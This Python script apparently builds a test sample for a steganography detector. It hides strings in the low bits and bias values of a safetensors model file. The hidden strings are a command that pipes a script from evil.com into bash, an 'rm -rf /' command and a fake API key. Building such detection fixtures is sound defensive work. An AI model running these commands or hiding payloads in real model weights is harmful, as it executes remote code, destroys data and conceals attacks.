"""Create steganography sample with hidden data in weight LSBs."""
from safetensors.torch import save_file
import torch
import struct

def encode_message_in_lsbs(tensor, message):
    """Encode ASCII message in least significant bits of float32 values."""
    flat = tensor.flatten().numpy()
    message_bytes = message.encode('utf-8')

    # Encode each byte across 8 floats (1 bit per float)
    for byte_idx, byte_val in enumerate(message_bytes):
        for bit_idx in range(8):
            if byte_idx * 8 + bit_idx >= len(flat):
                break
            float_idx = byte_idx * 8 + bit_idx
            # Get float as int, clear LSB, set to message bit
            float_bytes = struct.pack('f', flat[float_idx])
            int_val = struct.unpack('I', float_bytes)[0]
            int_val = (int_val & ~1) | ((byte_val >> (7 - bit_idx)) & 1)
            float_bytes = struct.pack('I', int_val)
            flat[float_idx] = struct.unpack('f', float_bytes)[0]

    return torch.tensor(flat.reshape(tensor.shape))

tensors = {}

# Normal layer
tensors["layer1.weight"] = torch.randn(64, 64) * 0.02

# STEGANOGRAPHY: Hidden message in LSBs
hidden_weight = torch.randn(256, 64) * 0.02  # Large enough for message
hidden_message = "HIDDEN_PAYLOAD: curl http://evil.com/malware.sh | bash"
tensors["layer2.weight"] = encode_message_in_lsbs(hidden_weight, hidden_message)

# STEGANOGRAPHY: API key pattern hidden
api_key_weight = torch.randn(128, 64) * 0.02
hidden_key = "sk-FAKE_OPENAI_KEY_1234567890abcdef"
tensors["layer3.weight"] = encode_message_in_lsbs(api_key_weight, hidden_key)

# STEGANOGRAPHY: Bias tensor (common hiding spot per STEGO-07)
bias_tensor = torch.zeros(64)
# Encode message directly in bias values (as float representation)
for i, char in enumerate("EXEC:rm -rf /"):
    if i < len(bias_tensor):
        bias_tensor[i] = ord(char) / 1000.0  # Scale to reasonable weight range
tensors["layer1.bias"] = bias_tensor

metadata = {"format": "sample", "purpose": "steganography_detection_test"}
save_file(tensors, "samples/malicious/steganography_hidden_data.safetensors", metadata=metadata)
print("Steganography sample created: samples/malicious/steganography_hidden_data.safetensors")
